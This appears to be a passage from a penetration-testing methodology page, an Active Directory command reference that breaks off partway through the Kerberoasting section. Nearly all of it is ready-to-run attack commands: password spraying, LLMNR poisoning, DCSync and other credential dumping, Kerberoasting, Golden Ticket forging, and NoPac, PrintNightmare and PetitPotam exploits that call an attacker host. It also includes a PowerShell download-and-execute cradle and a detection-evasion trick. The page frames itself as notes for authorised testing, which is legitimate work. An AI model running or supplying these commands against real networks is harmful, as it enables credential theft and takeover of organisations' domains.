---
layout: book
title: "Command Reference"
subtitle: "Every command from the Active Directory notes, grouped by tool and by phase, with placeholders for the lab values"
permalink: /methodology/ad-enumeration/command-reference/
---

Each command below comes from the [AD enumeration and attacks](/methodology/ad-enumeration/) notes. Replace the placeholders with your own values. The placeholders are listed on the [overview page](/methodology/ad-enumeration/#placeholder-legend).

> Run these only against systems you are authorised to test. Commands marked **(change)** modify AD or a host. Record them, and revert them when you are done.
{: .warning }

## Contents

1. [External recon](#external-recon)
2. [Internal recon and host discovery](#internal-recon-and-host-discovery)
3. [Null sessions and user enumeration](#null-sessions-and-user-enumeration)
4. [Password policy](#password-policy)
5. [Password spraying](#password-spraying)
6. [LLMNR and NBT-NS poisoning](#llmnr-and-nbt-ns-poisoning)
7. [Credentialed enumeration: NetExec, SMBMap, rpcclient](#credentialed-enumeration-netexec-smbmap-rpcclient)
8. [Impacket](#impacket)
9. [Windapsearch and ldapsearch](#windapsearch-and-ldapsearch)
10. [BloodHound and SharpHound](#bloodhound-and-sharphound)
11. [Active Directory PowerShell module](#active-directory-powershell-module)
12. [PowerView](#powerview)
13. [SharpView, Snaffler and Rubeus](#sharpview-snaffler-and-rubeus)
14. [Living off the land: host, network and WMI](#living-off-the-land-host-network-and-wmi)
15. [Living off the land: net, dsquery and PowerShell](#living-off-the-land-net-dsquery-and-powershell)
16. [Security controls](#security-controls)
17. [Kerberoasting](#kerberoasting)
18. [AS-REP roasting](#as-rep-roasting)
19. [ACL enumeration and abuse](#acl-enumeration-and-abuse)
20. [DCSync and mimikatz](#dcsync-and-mimikatz)
21. [Privileged access: RDP, WinRM, MSSQL](#privileged-access-rdp-winrm-mssql)
22. [Kerberos double hop](#kerberos-double-hop)
23. [Misconfigurations](#misconfigurations)
24. [Trusts and child-to-parent](#trusts-and-child-to-parent)
25. [Cross-forest](#cross-forest)
26. [Bleeding-edge CVEs](#bleeding-edge-cves)
27. [Cracking](#cracking)

---

## External recon

Look up the network block and ASN for an address range (BGP Toolkit web interface, no command line needed).

Check that a nameserver resolves for the domain:

```bash
nslookup NS1_HOSTNAME
nslookup NS2_HOSTNAME
```

Search for public PDFs on the target domain:

```text
filetype:pdf inurl:CORP.LOCAL
```

Search for email addresses on the target domain:

```text
intext:"@CORP.LOCAL" inurl:CORP.LOCAL
```

Query Dehashed for leaked credentials on the domain (records contain personal data, handle with care):

```bash
sudo python3 dehashed.py -q CORP.LOCAL -p
```

Build an employee-based username list from LinkedIn:

```bash
linkedin2username
```

---

## Internal recon and host discovery

Capture traffic on an interface:

```bash
sudo tcpdump -i INTERFACE
```

Watch LLMNR, NBT-NS and mDNS requests without poisoning (analyse mode):

```bash
sudo responder -I INTERFACE -A
```

Ping a whole range, showing only live hosts, with statistics:

```bash
fping -asgq TARGET_SUBNET/23
```

Full scan with OS and version detection, saved in all formats:

```bash
sudo nmap -v -A -iL hosts.txt -oA host-enum
```

Username enumeration with Kerberos pre-authentication (no password, no 4625 events):

```bash
kerbrute userenum -d CORP.LOCAL --dc DC_IP USERNAMES.txt -o valid_ad_users
```

---

## Null sessions and user enumeration

Enumerate users over an SMB null session:

```bash
enum4linux -U DC_IP | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"
```

Open an RPC null session:

```bash
rpcclient -U "" -N DC_IP
```

Inside rpcclient, list all domain users with their RIDs:

```text
enumdomusers
```

Inside rpcclient, look up a user by RID (hex):

```text
queryuser 0x457
```

Query the domain summary (user count, server role):

```text
querydominfo
```

Get the password policy from rpcclient:

```text
getdompwinfo
```

List users with NetExec (unauthenticated variant uses an empty user):

```bash
sudo nxc smb DC_IP -u '' -p '' --users
```

List users with LDAP anonymous bind:

```bash
ldapsearch -h DC_IP -x -b "DC=CORP,DC=LOCAL" -s sub "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "
```

List users with windapsearch (anonymous):

```bash
./windapsearch.py --dc-ip DC_IP -u "" -U
```

List users with NetExec and a valid account (shows `badPwdCount`):

```bash
sudo crackmapexec smb DC_IP -u USER_A -p PASS --users
```

Enumerate users with kerbrute from a list:

```bash
kerbrute userenum -d CORP.LOCAL --dc DC_IP /opt/usernames.txt
```

---

## Password policy

Get the policy with NetExec (credentialed):

```bash
crackmapexec smb DC_IP -u USER_A -p PASS --pass-pol
```

Get the policy with enum4linux (null session):

```bash
enum4linux -P DC_IP
```

Create a null session to the IPC$ share from Windows:

```text
net use \\DC01\ipc$ "" /u:""
```

Read the local password policy:

```text
net accounts
```

Read the domain policy from PowerView:

```powershell
Import-Module .\PowerView.ps1
Get-DomainPolicy
```

Read policy attributes with an LDAP anonymous bind:

```bash
ldapsearch -H DC_IP -x -b "DC=CORP,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
```

---

## Password spraying

Spray through rpcclient, one account at a time (a success prints an Authority Name):

```bash
for u in $(cat valid_users.txt); do rpcclient -U "$u%Welcome1" -c "getusername;quit" DC_IP | grep Authority; done
```

Spray with kerbrute (prints VALID LOGIN for successes):

```bash
kerbrute passwordspray -d CORP.LOCAL --dc DC_IP valid_users.txt Welcome1
```

Spray with NetExec (lines marked `[+]` are valid):

```bash
sudo crackmapexec smb DC_IP -u valid_users.txt -p Password123 | grep +
```

Spray an NT hash across a subnet with local-auth (one login per machine):

```bash
sudo crackmapexec smb --local-auth TARGET_SUBNET/23 -u administrator -H NTLM_HASH | grep +
```

Spray from Windows with DomainPasswordSpray (auto-builds the user list and skips accounts near lockout):

```powershell
Import-Module .\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
```

---

## LLMNR and NBT-NS poisoning

Start Responder and capture hashes (**change**: answers name requests):

```bash
sudo responder -I INTERFACE
```

Start Responder with the WPAD rogue proxy, fingerprinting, and forced NTLM (**change**):

```bash
sudo responder -I INTERFACE -wf -f -F -P -w
```

Crack captured NetNTLMv2 hashes:

```bash
hashcat -m 5600 captured_hashes.txt /path/to/wordlist.txt
```

Import Inveigh and list its parameters:

```powershell
Import-Module .\Inveigh.ps1
(Get-Command Invoke-Inveigh).Parameters
```

Run Inveigh with LLMNR, NBT-NS, console and file output (**change**):

```powershell
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```

Show captured NTLMv2 hashes in Inveigh's console:

```text
GET NTLMV2UNIQUE
GET NTLMV2USERNAMES
```

Disable NBT-NS on every interface (**change**):

```powershell
$regkey = "HKLM:SYSTEM\CurrentControlSet\services\NetBT\Parameters\Interfaces"
Get-ChildItem $regkey | foreach { Set-ItemProperty -Path "$regkey\$($_.pschildname)" -Name NetbiosOptions -Value 2 -Verbose }
```

Listen for a connection on port 389 to capture a device's LDAP bind (**change**):

```bash
nc -lvnp 389
```

---

## Credentialed enumeration: NetExec, SMBMap, rpcclient

List domain users with `badPwdCount`:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --users
```

List domain groups:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --groups
```

List logged-on users on a host:

```bash
sudo nxc smb TARGET_IP -u USER_A -p PASS --loggedon-users
```

List shares and permissions:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --shares
```

Search a share recursively and save results as JSON:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS -M spider_plus --share 'Department Shares'
```

Check SMB signing status on a range (relay candidates):

```bash
sudo nxc smb TARGET_SUBNET/23 --gen-relay-list relay_targets.txt
```

Search for GPP autologin passwords:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS -M gpp_autologin
```

List shares with SMBMap:

```bash
smbmap -u USER_A -p PASS -d CORP.LOCAL -H DC_IP
```

Recursively list directories only, in one share:

```bash
smbmap -u USER_A -p PASS -d CORP.LOCAL -H DC_IP -R 'Department Shares' --dir-only
```

Open an authenticated rpcclient session:

```bash
rpcclient -U "CORP\USER_A%PASS" DC_IP
```

---

## Impacket

Remote SYSTEM shell through a service, uploaded to ADMIN$ (**change**, noisy):

```bash
psexec.py CORP.LOCAL/USER_B:'PASSWORD'@TARGET_IP
```

Semi-interactive shell through WMI, one process per command:

```bash
wmiexec.py CORP.LOCAL/USER_B:'PASSWORD'@DC_IP
```

Dump every NTLM hash and Kerberos key from a DC (DCSync):

```bash
secretsdump.py -outputfile corp_hashes -just-dc CORP.LOCAL/USER_D@DC_IP
```

DCSync only NTLM hashes:

```bash
secretsdump.py -just-dc-ntlm CORP.LOCAL/USER_D@DC_IP
```

DCSync one account:

```bash
secretsdump.py -just-dc-user USERNAME CORP.LOCAL/USER_D@DC_IP
```

DCSync with account status (to filter disabled accounts):

```bash
secretsdump.py -user-status -just-dc CORP.LOCAL/USER_D@DC_IP
```

Brute-force SIDs to find the domain SID:

```bash
lookupsid.py CORP.LOCAL/USER_A@DC_IP
```

Get only the domain SID:

```bash
lookupsid.py CORP.LOCAL/USER_A@DC_IP | grep "Domain SID"
```

Request service tickets for all SPN accounts (Kerberoast):

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A -request
```

List SPN accounts without requesting tickets:

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A
```

Request a ticket for one account and save it:

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A -request-user SVC_SQL -outputfile tickets
```

Kerberoast across a forest trust:

```bash
GetUserSPNs.py -request -target-domain PARTNER.LOCAL CORP.LOCAL/USER_B -outputfile partner_tickets
```

Find accounts with pre-authentication disabled (AS-REP roast):

```bash
GetNPUsers.py CORP.LOCAL/ -dc-ip DC_IP -no-pass -usersfile valid_ad_users
```

Forge a Golden Ticket for a child domain with an extra parent SID:

```bash
ticketer.py -nthash KRBTGT_HASH -domain CHILD.CORP.LOCAL -domain-sid CHILD_DOMAIN_SID -extra-sid PARENT_ENTERPRISE_ADMINS_SID hacker
```

Use a ccache ticket from the environment:

```bash
export KRB5CCNAME=hacker.ccache
```

Get a shell with Kerberos auth and no password prompt:

```bash
psexec.py CHILD.CORP.LOCAL/hacker@DC01.CORP.LOCAL -k -no-pass -target-ip DC_IP
```

Run the whole child-to-parent escalation in one command:

```bash
raiseChild.py -target-exec DC_IP CHILD.CORP.LOCAL/CHILD_ADM
```

Check which print protocols a DC exposes (PrintNightmare prerequisite):

```bash
rpcdump.py @DC_IP | egrep 'MS-RPRN|MS-PAR'
```

Serve a DLL share for PrintNightmare (**change**: hosts a payload):

```bash
sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
```

Relay NTLM to AD CS web enrollment and request a DC certificate (**change**):

```bash
sudo ntlmrelayx.py -debug -smb2support --target http://CA01.CORP.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController
```

Request a TGT for a machine account with a certificate:

```bash
python3 /opt/PKINITtools/gettgtpkinit.py CORP.LOCAL/DC01$ -pfx-base64 CERT_FROM_RELAY dc01.ccache
```

Get a machine account's NT hash from its TGT:

```bash
python /opt/PKINITtools/getnthash.py -key AES_KEY CORP.LOCAL/DC01$
```

DCSync with a DC machine account's hash:

```bash
secretsdump.py -just-dc-user CORP/administrator "DC01$"@DC_IP -hashes LM_HASH:NTLM_HASH
```

DCSync with Kerberos (TGT in the ccache):

```bash
secretsdump.py -just-dc-user CORP/administrator -k -no-pass "DC01$"@DC01.CORP.LOCAL
```

Dump the krbtgt hash only:

```bash
secretsdump.py -just-dc-user CHILD/krbtgt CHILD.CORP.LOCAL/CHILD_ADM@CHILD_DC_IP
```

Query the ADIDNS zones for every record:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP
```

Resolve records that have no direct A answer:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP -r
```

Use Kerberos for the psexec step with no password prompt:

```bash
psexec.py CORP.LOCAL/USER_B@DC01.CORP.LOCAL -k -no-pass
```

Connect to MSSQL with Windows authentication:

```bash
mssqlclient.py CORP/USER_E@SQL_IP -windows-auth
```

Enable `xp_cmdshell` once connected (**change**; disable again after use):

```text
enable_xp_cmdshell
```

Run the NoPac scanner (checks for the flaw and reads the machine account quota):

```bash
sudo python3 scanner.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -use-ldap
```

Run NoPac for a semi-interactive SYSTEM-equivalent shell (**change**):

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 -shell --impersonate administrator -use-ldap
```

Run NoPac to DCSync the built-in administrator (**change**):

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 --impersonate administrator -use-ldap -dump -just-dc-user CORP/administrator
```

Run the PrintNightmare exploit against a DC (**change**):

```bash
sudo python3 CVE-2021-1675.py CORP.LOCAL/USER_A:PASS@DC_IP '\\ATTACKER_IP\CompData\backupscript.dll'
```

Coerce a DC to authenticate to your host with PetitPotam (**change**):

```bash
python3 PetitPotam.py ATTACKER_IP DC_IP
```

Run `bloodhound-python` from Linux (see BloodHound section for all options):

```bash
sudo bloodhound-python -u USER_A -p PASS -ns DC_IP -d CORP.LOCAL -c all
```

---

## Windapsearch and ldapsearch

List Domain Admins members:

```bash
python3 windapsearch.py --dc-ip DC_IP -u USER_A@CORP.LOCAL -p PASS --da
```

List privileged users (recursing nested groups):

```bash
python3 windapsearch.py --dc-ip DC_IP -u USER_A@CORP.LOCAL -p PASS -PU
```

List users anonymously:

```bash
./windapsearch.py --dc-ip DC_IP -u "" -U
```

Generic LDAP query for user accounts:

```bash
ldapsearch -h DC_IP -x -b "DC=CORP,DC=LOCAL" -s sub "(&(objectclass=user))"
```

LDAP query for the password policy attributes:

```bash
ldapsearch -H DC_IP -x -b "DC=CORP,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
```

---

## BloodHound and SharpHound

Collect everything from Linux:

```bash
sudo bloodhound-python -u USER_A -p PASS -ns DC_IP -d CORP.LOCAL -c all
```

Collect from a second domain (its DC as the resolver):

```bash
bloodhound-python -d PARTNER.LOCAL -dc DC03.PARTNER.LOCAL -c All -u USER_A@CORP.LOCAL -p PASS
```

Compress the JSON files for upload:

```bash
zip -r corp_bh.zip *.json
```

Start the Neo4j database that BloodHound uses:

```bash
sudo neo4j start
```

Collect everything with SharpHound on Windows:

```powershell
.\SharpHound.exe -c All --zipfilename CORP
```

Cypher: shortest path from a user to any computer it can reach over PowerShell remoting:

```cypher
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) RETURN p2
```

Cypher: shortest path from a user to any computer it has SQL admin on:

```cypher
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:SQLAdmin*1..]->(c:Computer) RETURN p2
```

---

## Active Directory PowerShell module

Show modules available on the host, with versions:

```powershell
Get-Module -ListAvailable
```

Load the AD module:

```powershell
Import-Module ActiveDirectory
```

Domain information (SID, functional level, child domains):

```powershell
Get-ADDomain
```

Accounts that have an SPN set (Kerberoast candidates):

```powershell
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
```

All trusts with type, direction and partner:

```powershell
Get-ADTrust -Filter *
```

All group names:

```powershell
Get-ADGroup -Filter * | select name
```

Details for one group:

```powershell
Get-ADGroup -Identity "Backup Operators"
```

Members of a group:

```powershell
Get-ADGroupMember -Identity "Backup Operators"
```

Users with a specific UAC bit (reversible encryption, `128`):

```powershell
Get-ADUser -Filter 'userAccountControl -band 128' -Properties userAccountControl
```

Enumerate computers with LAPS and their passwords (requires read rights):

```powershell
Get-LAPSComputers
```

Save every domain user's SAM account name to a file:

```powershell
Get-ADUser -Filter * | Select-Object -ExpandProperty SamAccountName > ad_users.txt
```

Enumerate ACLs on each user object and keep ones naming USER_B:

```powershell
foreach($line in [System.IO.File]::ReadLines("C:\Users\LOW_USER\Desktop\ad_users.txt")) {get-acl "AD:\$(Get-ADUser $line)" | Select-Object Path -ExpandProperty Access | Where-Object {$_.IdentityReference -match 'CORP\\USER_B'}}
```

Read the extended-rights GUID table to translate a GUID:

```powershell
Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" -Filter {ObjectClass -like 'ControlAccessRight'} -Properties * | Select Name,DisplayName,DistinguishedName,rightsGuid | ?{$_.rightsGuid -eq "00299570-246d-11d0-a768-00aa006e0529"} | fl
```

Get a specific user's AD attributes (SID, memberships, UAC):

```powershell
Get-DomainUser -Identity USER_D | select samaccountname,objectsid,memberof,useraccountcontrol | fl
```

Read the current members of a group (read only):

```powershell
Get-ADGroup -Identity "Help Desk Level 1" -Properties * | Select -ExpandProperty Members
```

---

## PowerView

Load PowerView:

```powershell
Import-Module .\PowerView.ps1
```

Convert a name to its SID:

```powershell
$sid = Convert-NameToSid USER_B
```

Convert a SID to a name:

```powershell
Convert-SidToName S-1-5-21-DOMAIN-SID-500
```

Export results to CSV (appends):

```powershell
Export-PowerViewCSV
```

Get a Kerberos ticket for an SPN and format it for hashcat:

```powershell
Get-DomainUser -Identity SVC_SQL | Get-DomainSPNTicket -Format Hashcat
```

Find accounts with SPNs (show samaccountname):

```powershell
Get-DomainUser * -spn | select samaccountname
```

Find accounts with SPNs and show their SPN values:

```powershell
Get-DomainUser -SPN -Properties samaccountname,ServicePrincipalName
```

Export all SPN tickets to CSV (**change**: writes a file):

```powershell
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\spn_tickets.csv -NoTypeInformation
```

Get the AD object for the current domain:

```powershell
Get-Domain
```

Get domain controllers:

```powershell
Get-DomainController
```

Get all users, or a specific one:

```powershell
Get-DomainUser -Identity USER_X -Domain CORP.LOCAL | Select-Object -Property name,samaccountname,description,memberof,whencreated,pwdlastset,lastlogontimestamp,accountexpires,admincount,userprincipalname,serviceprincipalname,useraccountcontrol
```

Get all computers:

```powershell
Get-DomainComputer
```

Get all groups:

```powershell
Get-DomainGroup
```

Get all OUs:

```powershell
Get-DomainOU
```

Find ACLs on domain objects with modify rights for non-built-in principals:

```powershell
Find-InterestingDomainAcl
```

Get all ACEs that name a SID, with GUIDs resolved:

```powershell
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}
```

Get the members of a group:

```powershell
Get-DomainGroupMember -Identity "Domain Admins"
```

Get members of a group including nested groups:

```powershell
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
```

Get servers that are likely file servers:

```powershell
Get-DomainFileServer
```

Get distributed file system shares:

```powershell
Get-DomainDFSShare
```

Get all GPOs, or one of them:

```powershell
Get-DomainGPO |select displayname
```

Get the default domain or DC policy:

```powershell
Get-DomainPolicy
```

Get local groups on a host:

```powershell
Get-NetLocalGroup -ComputerName MS01
```

Get local group members (for example Remote Desktop Users):

```powershell
Get-NetLocalGroupMember -ComputerName MS01 -GroupName "Remote Desktop Users"
```

Get members of Remote Management Users:

```powershell
Get-NetLocalGroupMember -ComputerName MS01 -GroupName "Remote Management Users"
```

Get open shares on a host:

```powershell
Get-NetShare -ComputerName MS01
```

Get session information on a host:

```powershell
Get-NetSession -ComputerName MS01
```

Check local admin on a host (True or False):

```powershell
Test-AdminAccess -ComputerName MS01
```

Find where a user is logged on:

```powershell
Find-DomainUserLocation
```

Find reachable shares on domain machines:

```powershell
Find-DomainShare
```

Find interesting files on readable shares:

```powershell
Find-InterestingDomainShareFile
```

Find machines where the current user is local admin:

```powershell
Find-LocalAdminAccess
```

Get domain trusts:

```powershell
Get-DomainTrust
```

Get forest trusts:

```powershell
Get-ForestTrust
```

Get users from outside their domain who are in local groups:

```powershell
Get-DomainForeignUser
```

Get foreign members of groups in a domain:

```powershell
Get-DomainForeignGroupMember -Domain PARTNER.LOCAL
```

Map every trust in the current domain and any others it sees:

```powershell
Get-DomainTrustMapping
```

Set a user's password with alternate credentials (**change**):

```powershell
Set-DomainUserPassword -Identity USER_C -AccountPassword $USER_C_Password -Credential $Cred -Verbose
```

Add a member to a group with alternate credentials (**change**):

```powershell
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'USER_C' -Credential $Cred2 -Verbose
```

Confirm a group membership:

```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName
```

Remove a member from a group (**change**; cleanup):

```powershell
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'USER_C' -Credential $Cred2 -Verbose
```

Set an SPN on an account (**change**; cleanup later):

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
```

Remove all SPNs from an account (**change**; cleanup):

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -Clear serviceprincipalname -Verbose
```

Set the owner of an object (**change**):

```powershell
Set-DomainObjectOwner
```

Add an ACE to an object (**change**):

```powershell
Add-DomainObjectACL
```

Write a value to a non-protected attribute (**change**):

```powershell
Set-DomainObject
```

Find ACLs for a group: `Convert-NameToSid` and `Get-DomainObjectACL` together:

```powershell
$itgroupsid = Convert-NameToSid "Information Technology"
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $itgroupsid} -Verbose
```

Find ACLs on the Domain Users group's GPO rights:

```powershell
$sid = Convert-NameToSid "Domain Users"
Get-DomainGPO | Get-ObjectAcl | ?{$_.SecurityIdentifier -eq $sid}
```

Read ACLs on the domain object for replication rights:

```powershell
Get-ObjectAcl "DC=CORP,DC=LOCAL" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights, SecurityIdentifier, ObjectAceType | fl
```

Find accounts that do not require pre-authentication (AS-REP):

```powershell
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl
```

Find accounts with `PASSWD_NOTREQD`:

```powershell
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
```

Find accounts with descriptions set:

```powershell
Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}
```

Check whether the Print Spooler is running on a DC:

```powershell
Import-Module .\SecurityAssessment.ps1
Get-SpoolStatus -ComputerName DC01.CORP.LOCAL
```

Test a credential on a remote shell with alternate credentials:

```powershell
get-domainuser -spn -credential $Cred | select samaccountname
```

---

## SharpView, Snaffler and Rubeus

Run SharpView (.NET port of PowerView) for a user:

```powershell
.\SharpView.exe Get-DomainUser -Identity USER_X
```

Run Snaffler against a domain, writing a log file, showing only data findings:

```powershell
.\Snaffler.exe -s -d CORP.LOCAL -o snaffler.log -v data
```

Run Snaffler showing only data findings, with no log file:

```powershell
.\Snaffler.exe -d CORP.LOCAL -s -v data
```

Count the Kerberoastable accounts and their encryption types:

```powershell
.\Rubeus.exe kerberoast /stats
```

Kerberoast accounts with `admincount=1`:

```powershell
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
```

Kerberoast one account:

```powershell
.\Rubeus.exe kerberoast /user:TESTSPN /nowrap
```

Kerberoast one account and request RC4 only:

```powershell
.\Rubeus.exe kerberoast /user:TESTSPN /nowrap /tgtdeleg
```

Kerberoast across a forest trust:

```powershell
.\Rubeus.exe kerberoast /domain:PARTNER.LOCAL /user:svc_mssql /nowrap
```

Get an AS-REP for a user, in hashcat format:

```powershell
.\Rubeus.exe asreproast /user:ASREP_USER /nowrap /format:hashcat
```

Request and load a TGT for a machine account from its certificate (**change**: loads a ticket):

```powershell
.\Rubeus.exe asktgt /user:DC01$ /certificate:CERT_BASE64 /ptt
```

---

## Living off the land: host, network and WMI

Show the computer name:

```text
hostname
```

Show the OS version and revision (PowerShell):

```powershell
[System.Environment]::OSVersion.Version
```

List installed hotfixes:

```text
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

Show adapter state and configuration:

```text
ipconfig /all
```

Show environment variables for the session:

```text
set
```

Show the domain the host belongs to:

```text
echo %USERDOMAIN%
```

Show the DC the host logs on to:

```text
echo %LOGONSERVER%
```

Show most of the host details in one command:

```text
systeminfo
```

Show every PowerShell module loaded or available:

```powershell
Get-Module
```

Show execution policy for each scope:

```powershell
Get-ExecutionPolicy -List
```

Relax the execution policy for the current process only:

```powershell
Set-ExecutionPolicy Bypass -Scope Process
```

Show environment values (paths, users, computer information):

```powershell
Get-ChildItem Env: | ft Key,Value
```

Show the current user's PowerShell history:

```powershell
Get-Content $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

Download and run a script in memory:

```powershell
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('URL'); COMMANDS"
```

Show the active PowerShell version:

```powershell
Get-Host
```

Start PowerShell 2.0 (downgrade; check logging first):

```powershell
powershell.exe -version 2
```

Show Windows Firewall status for all profiles:

```text
netsh advfirewall show allprofiles
```

Show Windows Defender service state:

```text
sc query windefend
```

Show Defender status and configuration:

```powershell
Get-MpComputerStatus
```

Show who is logged on to the host and whether a session is active:

```text
qwinsta
```

Show known hosts in the ARP table:

```text
arp -a
```

Show the routing table, with known networks:

```text
route print
```

Show the computer's identity, domain, manufacturer and roles:

```text
wmic computersystem get Name,Domain,Manufacturer,Model,Username,Roles /format:List
```

List all running processes:

```text
wmic process list /format:list
```

List domain information and domain controllers:

```text
wmic ntdomain list /format:list
```

Show the domain, its forest name and its DCs in a table:

```text
wmic ntdomain get Caption,Description,DnsForestName,DomainName,DomainControllerAddress
```

List local and domain accounts that have logged on:

```text
wmic useraccount list /format:list
```

List local groups:

```text
wmic group list /format:list
```

List system accounts used as service accounts:

```text
wmic sysaccount list /format:list
```

---

## Living off the land: net, dsquery and PowerShell

Password requirements (local):

```text
net accounts
```

Password and lockout policy (domain):

```text
net accounts /domain
```

Domain groups:

```text
net group /domain
```

Members of Domain Admins:

```text
net group "Domain Admins" /domain
```

Computers joined to the domain:

```text
net group "domain computers" /domain
```

Domain controller accounts:

```text
net group "Domain Controllers" /domain
```

Members of a named domain group:

```text
net group GROUP_NAME /domain
```

Domain groups (alternative spelling):

```text
net groups /domain
```

All local groups:

```text
net localgroup
```

Members of the local Administrators group, including Domain Admins:

```text
net localgroup administrators /domain
```

Members of the local Administrators group on this host:

```text
net localgroup Administrators
```

Add a user to the local Administrators group (**change**):

```text
net localgroup administrators USERNAME /add
```

Shares on the current host:

```text
net share
```

One domain account's details:

```text
net user ACCOUNT_NAME /domain
```

All domain users:

```text
net user /domain
```

The current user:

```text
net user %username%
```

Map a share to a drive letter (**change**):

```text
net use X: \\COMPUTER\SHARE
```

Computers in the domain:

```text
net view
```

Shares across the domain:

```text
net view /all /domain[:DOMAIN]
```

Shares on one computer:

```text
net view \\COMPUTER /ALL
```

Computers in the domain (alternative):

```text
net view /domain
```

Run the net function under a different name (evasion trick; detection rules may match `net.exe`):

```text
net1 user /domain
```

Search for all user objects:

```powershell
dsquery user
```

Search for all computer objects:

```powershell
dsquery computer
```

Search all objects in a container:

```powershell
dsquery * "CN=Users,DC=CORP,DC=LOCAL"
```

Find enabled users with PASSWD_NOTREQD (UAC `32`):

```powershell
dsquery * -filter "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=32))" -attr distinguishedName userAccountControl
```

Find domain controllers (UAC `8192`):

```powershell
dsquery * -filter "(userAccountControl:1.2.840.113556.1.4.803:=8192)" -limit 5 -attr sAMAccountName
```

Find accounts with pre-authentication disabled (UAC `4194304`):

```powershell
dsquery * -filter "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" -attr sAMAccountName
```

Find users who can change their password (UAC `64` not set):

```powershell
dsquery * -filter "(&(objectClass=user)(!userAccountControl:1.2.840.113556.1.4.803:=64))" -attr sAMAccountName
```

---

## Security controls

Show the effective AppLocker policy:

```powershell
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
```

Show the PowerShell language mode:

```powershell
$ExecutionContext.SessionState.LanguageMode
```

Find groups delegated to read LAPS passwords:

```powershell
Find-LAPSDelegatedGroups
```

Find principals with extended rights over LAPS-enabled computers:

```powershell
Find-AdmPwdExtendedRights
```

List LAPS-enabled computers with passwords and expiry (read rights needed):

```powershell
Get-LAPSComputers
```

---

## Kerberoasting

List every SPN in the domain (cmd):

```text
setspn.exe -Q */*
```

Request one service ticket in the current session (PowerShell):

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/SQL01.CORP.LOCAL:1433"
```

Request tickets for every SPN found by setspn:

```powershell
setspn.exe -T CORP.LOCAL -Q */* | Select-String '^CN' -Context 0,1 | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }
```

Output tickets as base64 blobs in Mimikatz:

```text
mimikatz # base64 /out:true
```

Export tickets from memory to `.kirbi` files in Mimikatz:

```text
mimikatz # kerberos::list /export
```

Remove line breaks from a base64 blob:

```bash
echo "BASE64_BLOB" | tr -d '\n' > encoded_file
```

Decode the base64 blob into a `.kirbi` file:

```bash
cat encoded_file | base64 -d > svc_sql.kirbi
```

Extract a crackable hash from a `.kirbi` file:

```bash
python2.7 kirbi2john.py svc_sql.kirbi
```

Rewrite the hash for hashcat (add the RC4 type `$23$`):

```bash
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > svc_sql_tgs_hashcat
```

Crack the TGS hash (RC4):

```bash
hashcat -m 13100 svc_sql_tgs_hashcat /path/to/wordlist.txt
```

Crack an AES TGS hash (AES-128 is `19600`, AES-256 is `19700`):

```bash
hashcat -m 19700 aes_tgs_hashes.txt /path/to/wordlist.txt
```

Find SPN accounts with PowerView:

```powershell
